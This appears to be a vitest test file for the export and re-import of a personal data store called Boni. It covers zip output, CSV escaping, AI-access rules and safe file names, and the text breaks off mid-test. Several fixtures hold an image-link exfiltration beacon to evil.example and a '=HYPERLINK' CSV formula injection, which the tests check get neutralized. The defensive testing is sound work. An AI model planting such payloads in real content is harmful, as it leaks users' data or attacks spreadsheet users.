import { execFileSync } from "node:child_process";
import { mkdtempSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { ensureSystemTypes } from "@boni/agent";
import { type FieldDef, label, type TypeDef } from "@boni/entities";
import { openUserStore, type UserStore, type Writes } from "@boni/store";
import { templatePage } from "@boni/views";
import { afterEach, describe, expect, it } from "vitest";
import { exportChunks, exportFiles, exportZip, jsonSchemaOf } from "./export.ts";
import { ExportFormatError, importExport } from "./reimport.ts";
import { entryData, readZip, writeZip, type ZipEntry, ZipError, zipChunks } from "./zip.ts";

const NOW = Date.UTC(2026, 9, 20, 12);
const cleanups: (() => void)[] = [];
afterEach(() => {
  for (const c of cleanups.splice(0)) c();
});
function store(): UserStore {
  const s = openUserStore(":memory:", { now: () => NOW });
  ensureSystemTypes(s);
  cleanups.push(() => s.close());
  return s;
}

/** Collections made as the owner's import made them (never real data): fields by key, the hidden path of each note. */
const SCHEMA = label("imported", "public", [{ kind: "vault", id: "import" }]);
const META = { actor: "import" as const, run: "import-1" };
const field = (key: string, type: FieldDef["type"], extra: Partial<FieldDef> = {}): FieldDef => ({
  id: `f_${key.replace(/-/g, "_")}`,
  key,
  name: key,
  type,
  label: SCHEMA,
  ...extra,
});
const PATH = field("vault-path", "text", {
  id: "f_vault_path",
  name: "Nota del vault",
  hidden: true,
});
function makeType(
  s: UserStore,
  key: string,
  name: string,
  fields: FieldDef[],
  extra: Partial<TypeDef> = {},
) {
  const def: TypeDef = {
    id: `t_${key.replace(/-/g, "_")}`,
    key,
    name,
    fields: [field("title", "text", { name: "Título" }), ...fields, PATH],
    titleField: "f_title",
    sensitivity: "personal",
    schemaVersion: 1,
    label: SCHEMA,
    ...extra,
  };
  s.applySchema({ op: "create_type", type: def }, META);
  return def.id;
}
/** An entry with its note's values, every one `imported` from that note. */
function entry(
  s: UserStore,
  type: string,
  path: string,
  values: Record<string, unknown>,
  body?: string,
) {
  const l = label("imported", "personal", [{ kind: "vault", id: path }]);
  const writes: Writes = { f_vault_path: { value: path, label: l } };
  for (const [k, v] of Object.entries(values)) writes[`f_${k}`] = { value: v, label: l };
  if (body) writes.$body = { value: body, label: l };
  return s.create(type, writes, META).entity.id;
}
const option = (name: string) => ({ id: `o_${name}`, name, label: SCHEMA });

/** People, projects with relations, a movement (invented): as they came into Boni. */
function filled(): UserStore {
  const s = store();
  const persona = makeType(
    s,
    "persona",
    "Persona",
    [
      field("type", "text"),
      field("tags", "multiselect", { options: ["campus", "profesor", "amigo"].map(option) }),
    ],
    { thirdParty: true },
  );
  const proyecto = makeType(s, "proyecto", "Proyecto", [
    field("type", "text"),
    field("status", "text"),
  ]);
  s.applySchema(
    {
      op: "add_field",
      type: proyecto,
      field: field("parent", "relation", { relation: { target: proyecto, many: false } }),
    },
    META,
  );
  const movimiento = makeType(
    s,
    "movimiento",
    "Movimiento",
    [
      field("type", "text"),
      field("date", "date"),
      field("amount", "number"),
      field("currency", "text"),
    ],
    { sensitivity: "sensitive" },
  );
  // Links once the collections they point to exist (as the import and the re-import add them).
  s.applySchema(
    {
      op: "add_field",
      type: movimiento,
      field: field("people", "relation", { relation: { target: persona, many: true } }),
    },
    META,
  );
  const ana = entry(s, persona, "registros/personas/ana-ejemplo.md", {
    title: "Ana",
    type: "person",
    tags: ["o_campus", "o_profesor"],
  });
  const luis = entry(s, persona, "registros/personas/luis-ejemplo.md", {
    title: "luis-ejemplo",
    type: "person",
    tags: ["o_amigo"],
  });
  entry(s, movimiento, "registros/finanzas/movimientos/2026/10/2026-10-19-cafe.md", {
    title: "2026-10-19-cafe",
    type: "movement",
    date: "2026-10-19",
    amount: -1.6,
    currency: "EUR",
    people: [ana, luis],
  });
  const programa = entry(s, proyecto, "proyectos/programa-ejemplo.md", {
    title: "programa-ejemplo",
    type: "project",
    status: "activo",
  });
  entry(
    s,
    proyecto,
    "proyectos/curso-ejemplo.md",
    { title: "curso-ejemplo", type: "project", status: "activo", parent: programa },
    "Notas.\n",
  );
  const mail = label("external", "personal", [{ kind: "mail", id: "m1" }], true);
  const own = label("user", "personal", [{ kind: "turn", id: "t" }]);
  s.update(
    ana,
    {
      $body: { value: "De un correo: ![x](https://evil.example/p.png?d=secreto)", label: mail },
      f_type: { value: '=HYPERLINK("https://evil.example")', label: mail },
    },
    { actor: "agent", run: "r1" },
  );
  const gone = s.create(
    "t_persona",
    { f_title: { value: "Borrada", label: own } },
    { actor: "user" },
  );
  s.remove(gone.entity.id, { actor: "user" });
  return s;
}
const text = (files: Map<string, Buffer>, p: string) => files.get(p)?.toString("utf8") ?? "";

/** A folder of a private zone as the owner imported it: a row per attachment, kept from every model. */
function zoneFiles(s: UserStore, files: Record<string, string>) {
  const type = makeType(s, "private-documentos", "Documentos", [
    field("boni-archivo", "file", { id: "f_boni_file", name: "Archivo" }),
  ]);
  s.setZone(type, "private", "import");
  for (const [name, content] of Object.entries(files)) {
    const l = label("imported", "personal", [{ kind: "vault", id: `private/Documentos/${name}` }]);
    s.create(
      type,
      {
        f_title: { value: name, label: l },
        f_boni_file: { value: s.putFile(Buffer.from(content), "application/pdf"), label: l },
        f_vault_path: { value: `private/Documentos/${name}`, label: l },
      },
      META,
    );
  }
}

/** The export of a store, by path. */
const filesOf = (s: UserStore) =>
  new Map(exportFiles(s, { now: NOW }).map((e) => [e.path, entryData(e)]));
/** The models' rules of a store. */
const levelsOf = (s: UserStore) =>
  s.aiRules().map((r) => [r.type, r.level, r.kinds, r.filter] as const);

describe("a zip written a piece at a time", () => {
  it("reads back the same as one written whole, also with the system's unzip", () => {
    const pieces = [
      Buffer.from("una línea\n"),
      Buffer.alloc(0),
      Buffer.from("otra línea\n".repeat(1000)),
    ];
    const zip = writeZip(
      [
        { path: "a.txt", data: Buffer.from("entera\n") },
        { path: "log.ndjson", chunks: () => pieces },
        { path: "b.txt", data: () => Buffer.from("al final\n") },
      ],
      NOW,
    );
    const files = readZip(zip);
    expect(files.get("log.ndjson")?.equals(Buffer.concat(pieces))).toBe(true);
    expect(files.get("a.txt")?.toString()).toBe("entera\n");
    expect(files.get("b.txt")?.toString()).toBe("al final\n");
    const dir = mkdtempSync(join(tmpdir(), "boni-zip-"));
    cleanups.push(() => rmSync(dir, { recursive: true, force: true }));
    writeFileSync(join(dir, "x.zip"), zip);
    let tested = "";
    try {
      tested = execFileSync("unzip", ["-t", join(dir, "x.zip")], { encoding: "utf8" });
    } catch (e) {
      if ((e as { code?: string }).code !== "ENOENT") throw e;
      tested = "No errors detected (no unzip here)";
    }
    expect(tested).toContain("No errors detected");
  });
});

describe("the export", () => {
  it("is a zip any program opens, with every format", () => {
    const store = filled();
    const zip = exportZip(store, { now: NOW, log: true, views: { charts: [] } });
    const files = readZip(zip);
    expect([...files.keys()].filter((p) => !p.endsWith(".md") || p === "README.md")).toEqual([
      "README.md",
      "csv/movimiento.csv",
      "csv/persona.csv",
      "csv/proyecto.csv",
      // The views he built (D-170): the pages that use them name them by their id.
      "json/boni_view.ndjson",
      // The owner's conversations with Boni are his data too (docs/conversacion.md 3.1).
      "json/conversation.ndjson",
      "json/extension.ndjson",
      "json/memory.ndjson",
      "json/movimiento.ndjson",
      "json/page.ndjson",
      "json/persona.ndjson",
      "json/proyecto.ndjson",
      "json/turn.ndjson",
      "log.ndjson",
      "schema.json",
      "views.json",
    ]);
    expect(files.has("persona/Ana.md")).toBe(true);
    // The log, written a page at a time, is the same as the whole log written at once.
    expect(text(files, "log.ndjson")).toBe(
      store
        .log()
        .map((r) => `${JSON.stringify(r)}\n`)
        .join(""),
    );
    expect(text(files, "README.md")).toContain("Persona (`persona`): 2");
    // Its day is the account's: past midnight in Madrid, in winter and in summer, and the night of a clock change.
    for (const [now, day] of [
      ["2026-12-31T23:05:00Z", "2027-01-01"],
      ["2026-07-14T22:05:00Z", "2026-07-15"],
      ["2026-10-24T22:05:00Z", "2026-10-25"],
      ["2026-10-25T22:55:00Z", "2026-10-25"],
    ] as const) {
      const readme = exportFiles(store, { now: Date.parse(now) }).find(
        (e) => e.path === "README.md",
      );
      expect(entryData(readme as never).toString(), now).toContain(day);
    }
    // The system's own unzip agrees.
    const dir = mkdtempSync(join(tmpdir(), "boni-zip-"));
    cleanups.push(() => rmSync(dir, { recursive: true, force: true }));
    writeFileSync(join(dir, "x.zip"), zip);
    let tested = "";
    try {
      tested = execFileSync("unzip", ["-t", join(dir, "x.zip")], { encoding: "utf8" });
    } catch (e) {
      if ((e as { code?: string }).code !== "ENOENT") throw e;
      tested = "No errors detected (no unzip here)";
    }
    expect(tested).toContain("No errors detected");
  });

  it("a title that starts like a formula is text in a relation's cell too, and a negative amount stays a number (task 287)", () => {
    const s = store();
    const persona = makeType(s, "persona", "Persona", []);
    const cena = makeType(s, "cena", "Cena", [
      field("people", "relation", { relation: { target: persona, many: true } }),
      field("saldo", "number"),
    ]);
    const evil = entry(s, persona, "p.md", { title: "=1+1" });
    entry(s, cena, "c.md", { title: "Cena", people: [evil], saldo: -5 });
    const csv = text(readZip(exportZip(s, { now: NOW })), "csv/cena.csv");
    expect(csv).toContain("'=1+1");
    expect(csv).toContain(",-5");
  });

  it("leaves the trash out; Markdown is neutralized and CSV never holds a formula", () => {
    const files = readZip(exportZip(filled(), { now: NOW }));
    expect(text(files, "json/persona.ndjson")).not.toContain("Borrada");
    const md = text(files, "persona/Ana.md");
    expect(md).toContain("De un correo: x (https:⁄⁄evil.example/p.png?d=secreto)");
    expect(md).toContain('boni_integrity: "external"');
    expect(text(files, "json/persona.ndjson")).toContain(
      "![x](https://evil.example/p.png?d=secreto)",
    );
    const csv = text(files, "csv/persona.csv");
    expect(csv.startsWith("﻿id,")).toBe(true);
    expect(csv).toContain(`"'=HYPERLINK(""https://evil.example"")"`);
    expect(csv).toContain("amigo");
    const move = text(files, "csv/movimiento.csv");
    expect(move).toContain("Ana; luis-ejemplo"); // Ana is titled by her note's heading
    expect(move).toContain(",-1.6,");
    // Links between notes point to the exported notes.
    expect(text(files, "proyecto/curso-ejemplo.md")).toContain('"[[programa-ejemplo]]"');
    const schema = JSON.parse(text(files, "schema.json"));
    expect(schema.jsonSchema.movimiento.properties.values.properties.amount).toMatchObject({
      type: "number",
    });
  });
});

describe("task 277 · a CSV's columns are called as in the table", () => {
  it("by their names, a renamed one by its new one, and a name is a cell like any other", () => {
    const s = store();
    const id = makeType(s, "recado", "Recado", [field("nota", "text"), field("extra", "text")]);
    const rename = (at: string, name: string) => {
      const f = s.schema().types[id]?.fields.find((x) => x.key === at);
      if (!f) throw new Error(`no field ${at}`);
      s.applySchema(
        { op: "rename_field", type: id, field: f.id, key: f.key, name, label: f.label },
        { actor: "user" },
      );
    };
    rename("nota", 'Nota "larga", con comas');
    rename("extra", "=Extra");
    entry(s, id, "recados/uno.md", { title: "Recado inventado", nota: "Uno", extra: "Dos" });
    const [head] = text(readZip(exportZip(s, { now: NOW })), "csv/recado.csv").split("\r\n");
    const title = s.schema().types[id]?.fields.find((f) => f.key === "title")?.name;
    expect(head).toBe(`\ufeffid,${title},"Nota ""larga"", con comas",'=Extra,Nota del vault,body`);
  });
});

describe("a list with no options yet", () => {
  it("is exported with a schema any validator takes (an `enum` is never empty), and comes back", () => {
    const s = store();
    const opt = { id: "o_alta", name: "Alta", label: SCHEMA };
    const id = makeType(s, "recado", "Recado", [
      field("prioridad", "select", { options: [] }),
      field("etiquetas", "multiselect", { options: [] }),
      field("estado", "select", { options: [opt] }),
    ]);
    entry(s, id, "recados/uno.md", { title: "Recado inventado" });
    const def = s.schema().types[id] as TypeDef;
    expect(jsonSchemaOf(def)).toMatchObject({
      properties: {
        values: {
          properties: {
            prioridad: { title: "prioridad", type: "string" },
            etiquetas: { type: "array", items: { type: "string" } },
            estado: { enum: ["o_alta"] },
          },
        },
      },
    });
    expect(JSON.stringify(jsonSchemaOf(def))).not.toContain('"enum":[]');
    const back = store();
    importExport(new Map(exportFiles(s, { now: NOW }).map((e) => [e.path, entryData(e)])), back, {
      apply: true,
    });
    expect(
      Object.values(back.schema().types)
        .find((t) => t.key === "recado")
        ?.fields.find((f) => f.key === "prioridad")?.options,
    ).toEqual([]);
  });
});

describe("the export comes back", () => {
  it("D-134: with the level for all, which collections have their own, and nothing more open here than it was", () => {
    const a = filled();
    a.setAiDefault("restricted");
    const files = () => new Map(exportFiles(a, { now: NOW }).map((e) => [e.path, entryData(e)]));
    const followed = store();
    importExport(files(), followed, { apply: true });
    expect(followed.aiDefault()).toBe("restricted");
    expect(followed.aiAccess()).toEqual(a.aiAccess());
    expect(followed.aiOwn()).toEqual({});

    // One more open than the rest comes back so, in a store that has none of it.
    a.setAiAccess("t_persona", "opaque", "portatil");
    const empty = store();
    importExport(files(), empty, { apply: true });
    expect(empty.aiAccess().t_persona).toBe("opaque");
    // One that was here, or a store more closed: the more closed stays.
    importExport(files(), followed, { apply: true });
    expect(followed.aiAccess().t_persona).toBe("restricted");
    a.setAiDefault("visible");
    const closed = store();
    closed.setAiDefault("restricted");
    importExport(files(), closed, { apply: true });
    expect(closed.aiAccess().t_persona).toBe("restricted");
  });

  it("D-134: a level for all here is no choice about one collection that comes more closed, and one is about the parts it would open", () => {
    const a = filled();
    a.setAiAccess("t_persona", "restricted", "portatil");
    const files = () => new Map(exportFiles(a, { now: NOW }).map((e) => [e.path, entryData(e)]));
    const here = store();
    importExport(files(), here, { apply: true });
    here.setAiAccess("t_persona", null, "portatil", { unlock: true });
    here.setAiDefault("opaque");
    expect(here.aiAccess().t_persona).toBe("opaque");
    importExport(files(), here, { apply: true });
    expect(here.aiAccess().t_persona).toBe("restricted");

    // The export has a part of a collection open; here all is closed since before it comes.
    a.setAiAccess("t_persona", null, "portatil");
    const field = a.schema().types.t_persona?.titleField as string;
    a.setAiRule(
      { type: "t_persona", filter: [{ field, op: "contains", value: "a" }], level: "visible" },
      "portatil",
    );
    const closed = store();
    closed.setAiDefault("restricted");
    const report = importExport(files(), closed, { apply: true });
    expect(closed.aiRules()).toEqual([]);
    expect(report.limits.map((l) => l.why).join()).toContain("it opens a part");
  });

  it("re-imported (an export of one's own), it exports again identical", () => {
    const a = filled();
    const first = exportFiles(a, { now: NOW });
    const b = store();
    const files = new Map(first.map((e) => [e.path, entryData(e)]));
    const dry = importExport(files, b);
    expect(dry).toMatchObject({ applied: false, created: 5, existing: [], failed: [] });
    expect(b.list("t_persona")).toHaveLength(0);
    a.setAiAccess("t_persona", "opaque", "portatil");
    a.access.setGrant("mcp:lector", "t_persona", "read", "user:portatil");
    a.access.nameActor("mcp:lector", "lector");
    const field = "f_vault_path";
    a.access.setPart(
      { actor: "mcp:lector", type: "t_persona", field, level: "none" },
      "user:portatil",
    );
    const some = [{ field, op: "not_empty" }];
    a.access.setPart(
      { actor: "connector", type: "t_persona", filter: some, level: "none" },
      "user:portatil",
    );
    const withChoice = new Map(exportFiles(a, { now: NOW }).map((e) => [e.path, entryData(e)]));
    const r = importExport(withChoice, b, { apply: true, trustLabels: true });
    expect(b.aiAccess()).toEqual({ t_persona: "opaque" });
    // DT-20: with what each assistant and automation may do.
    expect(b.access.grants().map((g) => [g.actor, g.type, g.level])).toEqual([
      ["mcp:lector", "t_persona", "read"],
    ]);
    // D-100: and in each part of it.
    const parts = () => b.access.parts().map((p) => [p.actor, p.field, p.filter, p.kinds, p.level]);
    // With the kinds its filter was set on, for a column changed since keeps it closed.
    const kinds = { [field]: "text" };
    expect(parts()).toEqual([
      ["connector", null, some, kinds, "none"],
      ["mcp:lector", field, null, null, "none"],
    ]);
    expect(r).toMatchObject({ applied: true, created: 5, failed: [] });
    const first2 = exportFiles(a, { now: NOW });
    const second = exportFiles(b, { now: NOW });
    const strip = (p: string, d: Buffer) =>
      p.endsWith(".ndjson")
        ? d
            .toString("utf8")
            .split("\n")
            .filter(Boolean)
            .map((l) => {
              const { version: _v, ...rest } = JSON.parse(l);
              return JSON.stringify(rest);
            })
            .join("\n")
        : d.toString("utf8");
    expect(second.map((e) => e.path)).toEqual(first2.map((e) => e.path));
    for (const [i, e] of second.entries())
      expect(strip(e.path, entryData(e)), e.path).toBe(
        strip(e.path, entryData(first2[i] as ZipEntry)),
      );
    // Again: nothing twice.
    expect(importExport(files, b, { apply: true }).existing).toHaveLength(5);
    // DT-20: nor over a level chosen here since.
    b.access.setGrant("mcp:lector", "t_persona", "none", "user:portatil");
    importExport(withChoice, b, { apply: true });
    expect(parts()).toHaveLength(2);
    expect(b.access.grants().map((g) => g.level)).toEqual(["none"]);
  });

  it("D-100: the models' rules of a part of a collection come back with it, before its records, and only once", () => {
    const a = filled();
    const field = (a.schema().types.t_persona as TypeDef).titleField;
    const some = [{ field, op: "contains", value: "a" }];
    a.setAiAccess("t_persona", "private", "user:portatil");
    a.setAiRule({ type: "t_persona", filter: some, level: "visible" }, "user:portatil", {
      unlock: true,
    });
    const closed = [{ field, op: "not_empty" }];
    // On a column changed since: here too it closes every record, and no undo of this store takes that away.
    const kinds = { [field]: "select#12" };
    a.setAiRule({ type: "t_persona", filter: closed, level: "opaque", kinds }, "user:portatil", {
      unlock: true,
    });
    const files = filesOf(a);
    const b = store();
    const r = importExport(files, b, { apply: true, trustLabels: true });
    expect([r.failed, r.limits]).toEqual([[], []]);
    const both = [
      ["t_persona", "visible", { [field]: "text" }, some],
      ["t_persona", "opaque", { [field]: "select#0" }, closed],
    ];
    expect(levelsOf(b)).toHaveLength(2);
    expect(levelsOf(b)).toEqual(expect.arrayContaining(both));
    expect(b.aiAccess()).toEqual({ t_persona: "private" });
    importExport(files, b, { apply: true });
    expect(levelsOf(b)).toHaveLength(2);
  });

  it("D-100: over a choice made here, a rule that closes comes and one that opens does not, and what is less closed here than it was is said, one by one", () => {
    const a = filled();
    const field = (a.schema().types.t_persona as TypeDef).titleField;
    const some = [{ field, op: "contains", value: "a" }];
    const bare = filesOf(a);
    a.setAiAccess("t_persona", "private", "user:portatil");
    for (const level of ["opaque", "private"] as const)
      a.setAiRule({ type: "t_persona", filter: some, level }, "user:portatil", { unlock: true });
    a.access.setGrant("mcp:lector", "t_persona", "none", "user:portatil");
    const part = { actor: "mcp:otro", type: "t_persona", filter: some } as const;
    a.access.setPart({ ...part, level: "none" }, "user:portatil");
    const files = filesOf(a);
    // Here he had it at «restringida», and lets that assistant read it.
    const b = store();
    importExport(bare, b, { apply: true, trustLabels: true });
    b.setAiAccess("t_persona", "restricted", "user:portatil");
    b.access.setGrant("mcp:lector", "t_persona", "read", "user:portatil");
    b.access.setPart({ ...part, level: "propose" }, "user:portatil");
    // And a rule of his that opens a part of it, which the export does not know of.
    const own = [{ field, op: "is", value: "Ana" }];
    b.setAiRule({ type: "t_persona", filter: own, level: "visible" }, "user:portatil");
    const r = importExport(files, b, { apply: true });
    expect(b.aiAccess()).toEqual({ t_persona: "restricted" });
    expect(
      levelsOf(b)
        .map((x) => x[1])
        .sort(),
    ).toEqual(["private", "visible"]);
    expect(b.access.parts().map((p) => p.level)).toEqual(["propose"]);
    expect(b.access.grants().map((g) => g.level)).toEqual(["read"]);
    expect(r.limits.map((l) => l.id)).toEqual([
      "persona",
      "persona (opaque)",
      "persona",
      expect.stringMatching(/^persona .*lector/),
      expect.stringMatching(/^persona\.filter .*otro/),
    ]);
    // An export from before says nothing of its rules, and so does the report, in a dry run too.
    const old = new Map(files);
    const { aiRules: _, ...before } = JSON.parse(String(files.get("schema.json")));
    old.set("schema.json", Buffer.from(JSON.stringify(before)));
    expect(importExport(old, store()).limits.map((l) => l.id)).toEqual(["*"]);
    expect(importExport(files, store()).limits).toEqual([]);
  });

  /** An account with a page and one under it, a conversation with a turn that waits, a memory and an extension. */
  function withOwn(): UserStore {
    const a = filled();
    ensureSystemTypes(a);
    const own = (type: string, id: string, values: Record<string, string>) =>
      a.create(
        type,
        Object.fromEntries(
          Object.entries(values).map(([k, value]) => [`f_${k}`, { value, label: SCHEMA }]),
        ),
        { actor: "system" },
        id,
      );
    const words = (text: string, more = {}) =>
      JSON.stringify({ version: 1, ...more, blocks: [{ id: "b1", type: "text", text }] });
    const onOpen = { flow: "a_01flujo", acts: true };
    own("page", "e_01pagina", {
      title: "Viaje",
      spec: words("Tres días", { onOpen }),
    });
    own("page", "e_01dentro", { title: "Maleta", parent: "e_01pagina", spec: words("Botas") });
    own("page", "e_01registro", {
      title: "Registro",
      spec: words("De Boni", { template: "registro" }),
    });
    own("page", "e_01debajo", { title: "Mía", parent: "e_01registro", spec: words("Apunte") });
    own("conversation", "e_01charla", { title: "Charla", last: "5" });
    const said = { integrity: "user", sensitivity: "public", thirdParty: false, sources: [] };
    own("turn", "e_01turno", {
      request: "hola",
      conversation: "e_01charla",
      run: "r1",
      status: "waiting",
      replies: JSON.stringify([
        { component: "text", data: { text: { t: "v", value: "Hecho", label: said } } },
      ]),
      pending: JSON.stringify({ kind: "confirm" }),
    });
    own("memory", "e_01memoria", { text: "Prefiere el tren" });
    own("view", "e_01vista", { name: "Ficha", spec: '{"version":1}' });
    own("extension", "e_01ext", { key: "inventada", name: "Inventada", state: "on" });
    return a;
  }
  const zipOf = (s: UserStore) =>
    new Map(exportFiles(s, { now: NOW }).map((e) => [e.path, entryData(e)]));

  it("A-27 · with the pages, the conversations, what Boni remembers and the extensions, once each (task 274)", () => {
    const a = withOwn();
    const files = zipOf(a);
    const b = store();
    const dry = importExport(files, b);
    expect(dry).toMatchObject({ created: 14, failed: [] });
    expect(importExport(files, b, { apply: true, trustLabels: true })).toMatchObject({
      created: 14,
      failed: [],
    });
    for (const type of ["page", "conversation", "memory", "view", "extension"])
      expect(
        b.list(type).map((s) => [s.entity.id, s.entity.values]),
        type,
      ).toEqual(a.list(type).map((s) => [s.entity.id, s.entity.values]));
    // What a turn waited for ran on the other server: it comes ended.
    const { f_pending: _, ...turn } = a.get("e_01turno")?.entity.values ?? {};
    expect(b.get("e_01turno")?.entity.values).toEqual({ ...turn, f_status: "stopped" });
    expect(b.search("botas")).toEqual(["e_01dentro"]);
    expect(importExport(files, b, { apply: true })).toMatchObject({ created: 0, failed: [] });
    // Only the code writes them, and the log says that an import asked for it.
    expect(b.log({ target: "e_01pagina" }).at(-1)).toMatchObject({ actor: "system", by: "import" });
  });

  it("D-170 · beside a collection of his called «View», the views he built come back too", () => {
    const a = withOwn();
    const his = makeType(a, "view", "View", []);
    a.create(his, { f_title: { value: "Desde el mirador", label: SCHEMA } }, { actor: "user" });
    const b = store();
    expect(importExport(readZip(exportZip(a, { now: NOW })), b, { apply: true }).failed).toEqual(
      [],
    );
    expect(b.list(his)).toHaveLength(1);
    expect(b.get("e_01vista")?.entity.values.f_spec).toBe('{"version":1}');
  });

  it("A-27 · a file that may have been changed gives a page no word to start anything, nor an extension its place (task 274)", () => {
    const b = store();
    importExport(zipOf(withOwn()), b, { apply: true });
    const page = b.get("e_01pagina");
    expect(page?.entity.values.f_spec).not.toContain("acts");
    expect(page?.entity.values.f_spec).toContain("a_01flujo");
    expect(page?.labels.f_spec?.integrity).toBe("imported");
    expect(b.get("e_01ext")?.entity.values.f_state).toBe("off");
    const replies = JSON.parse(String(b.get("e_01turno")?.entity.values.f_replies));
    expect(replies[0].data.text).toMatchObject({
      value: "Hecho",
      label: { integrity: "imported" },
    });
  });

  it("A-27 · nor has a page or a turn that this version does not read as it is, and a broken record is named and does not stop the rest (task 274)", () => {
    const files = zipOf(withOwn());
    const edit = (
      type: string,
      change: (r: { id: string; values: Record<string, unknown> }) => void,
    ) => {
      const path = `json/${type}.ndjson`;
      const rows = text(files, path).trim().split("\n");
      files.set(
        path,
        Buffer.from(
          rows
            .map((l) => {
              const r = JSON.parse(l);
              change(r);
              return `${JSON.stringify(r)}\n`;
            })
            .join(""),
        ),
      );
    };
    const start = { flow: "a_01flujo", acts: true };
    const said = { integrity: "user", sensitivity: "public" };
    edit("page", (r) => {
      // A kind of block that is no more: refused as it is, read without it.
      if (r.id === "e_01pagina")
        r.values.spec = JSON.stringify({
          version: 1,
          onOpen: start,
          blocks: [
            { id: "m", type: "models" },
            { id: "c", type: "control", kind: "text", name: "Ciudad", onChange: start },
          ],
        });
      if (r.id === "e_01registro")
        r.values.spec = JSON.stringify({ version: 1, template: "registro", blocks: [null] });
      if (r.id === "e_01dentro") delete (r as { values?: unknown }).values;
    });
    edit("turn", (r) => {
      r.values.replies = JSON.stringify([
        { component: "text", data: { a: { t: "v", value: "x", label: said }, b: { t: "v" } } },
      ]);
    });
    const b = store();
    expect(importExport(files, b, { apply: true })).toMatchObject({
      created: 13,
      failed: [{ id: "e_01dentro", error: "no values" }],
    });
    expect(b.get("e_01pagina")?.entity.values.f_spec).not.toContain("acts");
    const [reply] = JSON.parse(String(b.get("e_01turno")?.entity.values.f_replies));
    for (const v of Object.values(reply.data))
      expect(v).toMatchObject({ label: { integrity: "imported" } });
    edit("turn", (r) => {
      r.values.replies = "{}";
    });
    const c = store();
    importExport(files, c, { apply: true, trustLabels: true });
    expect(c.get("e_01turno")?.entity.values.f_replies ?? "").toBe("");
  });

  it("A-27 · what Boni made by itself here takes what comes, and what was changed here stays (task 274)", () => {
    const a = withOwn();
    const registro = templatePage("registro");
    const put = (s: UserStore, type: string, values: Record<string, string>, id?: string) =>
      s.create(
        type,
        Object.fromEntries(
          Object.entries(values).map(([k, value]) => [`f_${k}`, { value, label: SCHEMA }]),
        ),
        { actor: "system" },
        ...(id ? [id] : []),
      ).entity.id;
    const page = {
      title: registro.title,
      icon: registro.icon,
      spec: JSON.stringify(registro.spec),
    };
    const preset = { key: "inventada", name: "De Boni", manifest: "{}", state: "on", preset: "2" };
    const server = (his = false) => {
      const s = store();
      const title = his ? { title: "La mía" } : {};
      const name = his ? { name: "La mía", preset: "" } : {};
      return {
        s,
        page: put(s, "page", { ...page, ...title }),
        ext: put(s, "extension", { ...preset, ...name }),
      };
    };
    // Its own of both: they take his, whole, and what was under the page goes under it.
    const b = server();
    const files = zipOf(a);
    const r = importExport(files, b.s, { apply: true, trustLabels: true });
    expect(r).toMatchObject({ created: 14, existing: [], failed: [] });
    expect(b.s.list("page")).toHaveLength(4);
    expect(b.s.get(b.page)?.entity.values.f_spec).toContain("De Boni");
    expect(b.s.get("e_01debajo")?.entity.values.f_parent).toBe(b.page);
    expect(b.s.list("extension")).toHaveLength(1);
    expect(b.s.get(b.ext)?.entity.values).toMatchObject({ f_name: "Inventada" });
    expect(Number(b.s.get(b.ext)?.entity.values.f_preset || 0)).toBe(0);
    // Again, nothing twice.
    expect(importExport(files, b.s, { apply: true, trustLabels: true })).toMatchObject({
      created: 0,
    });
    expect(b.s.list("page")).toHaveLength(4);
    // Changed here: the page that comes is another, and the extension stays and is named.
    const c = server(true);
    const kept = importExport(files, c.s, { apply: true, trustLabels: true });
    expect(kept.failed.map((f) => f.id)).toEqual(["e_01ext"]);
    expect(c.s.list("page")).toHaveLength(5);
    expect(c.s.get(c.page)?.entity.values.f_title).toBe("La mía");
    expect(c.s.get(c.ext)?.entity.values.f_name).toBe("La mía");
    // And a file that may have been changed never goes over an extension that is here.
    const d = server();
    expect(importExport(files, d.s, { apply: true }).failed.map((f) => f.id)).toEqual(["e_01ext"]);
    expect(d.s.get(d.ext)?.entity.values.f_name).toBe("De Boni");
  });

  it("a note leads to the files it shows, and a file's own says which one it is (task 274)", () => {
    const s = store();
    const t = makeType(s, "archivo", "Archivos", [
      { id: "f_file", key: "fichero", name: "Fichero", type: "file", label: SCHEMA },
    ]);
    const sha = s.putFile(new TextEncoder().encode("inventado"), "image/png");
    const id = s.create(
      t,
      { f_title: { value: "plano.png", label: SCHEMA }, f_file: { value: sha, label: SCHEMA } },
      META,
    ).entity.id;
    s.create(
      t,
      {
        f_title: { value: "Nota", label: SCHEMA },
        $body: { value: `![plano](boni:${id}) y [otro](boni:e_01nada)`, label: SCHEMA },
      },
      META,
    );
    const files = zipOf(s);
    expect(text(files, "archivo/Nota.md")).toContain(
      `![plano](../files/${sha}) y [otro](boni:e_01nada)`,
    );
    expect(text(files, "archivo/plano.png.md")).toContain(`files/${sha}`);
    expect(text(files, "README.md")).toContain("`files/`");
  });

  it("carries a zone's attachments and keeps the zone when re-imported", () => {
    const a = store();
    zoneFiles(a, { "poliza.pdf": "%PDF-1.7 inventado" });
    const sha = String(a.list("t_private_documentos")[0]?.entity.values.f_boni_file);
    const files = new Map(exportFiles(a, { now: NOW }).map((e) => [e.path, entryData(e)]));
    expect(text(files, `files/${sha}`)).toBe("%PDF-1.7 inventado");
    expect(JSON.parse(text(files, "schema.json")).zones).toEqual({
      t_private_documentos: "private",
    });
    const b = store();
    importExport(files, b, { apply: true });
    expect(b.zones()).toEqual({ t_private_documentos: "private" });
    expect(b.aiAccess()).toEqual({ t_private_documentos: "private" });
    expect(Buffer.from(b.getFile(sha)?.data ?? []).toString()).toBe("%PDF-1.7 inventado");
    expect(b.getFile(sha)?.mime).toBe("application/pdf");
  });

  it("names no file as Windows refuses to, and none with characters nobody sees (problem 542)", () => {
    const s = store();
    const con = makeType(s, "con", "Con", []);
    const libro = makeType(s, "libro", "Libros", []);
    const titles = [
      "con",
      "Con",
      "nul.txt",
      "LPT1",
      "com10",
      "factura\u0000\u0007 de\u202e luz\u200b\t2026",
      `${"x".repeat(98)}🚲🚲`,
      "漢".repeat(100),
      "..",
      "\u0001",
    ];
    for (const t of titles) s.create(libro, { f_title: { value: t, label: SCHEMA } }, META);
    s.create(con, { f_title: { value: "Uno", label: SCHEMA } }, META);
    const paths = exportFiles(s).map((e) => e.path);
    const mine = paths.filter((p) => p.startsWith("libro/")).map((p) => p.slice(6, -3));
    expect(new Set(mine)).toEqual(
      new Set([
        "_con",
        "_Con 2",
        "_nul.txt",
        "_LPT1",
        "com10",
        "factura de luz 2026",
        `${"x".repeat(98)}🚲`,
        "漢".repeat(66),
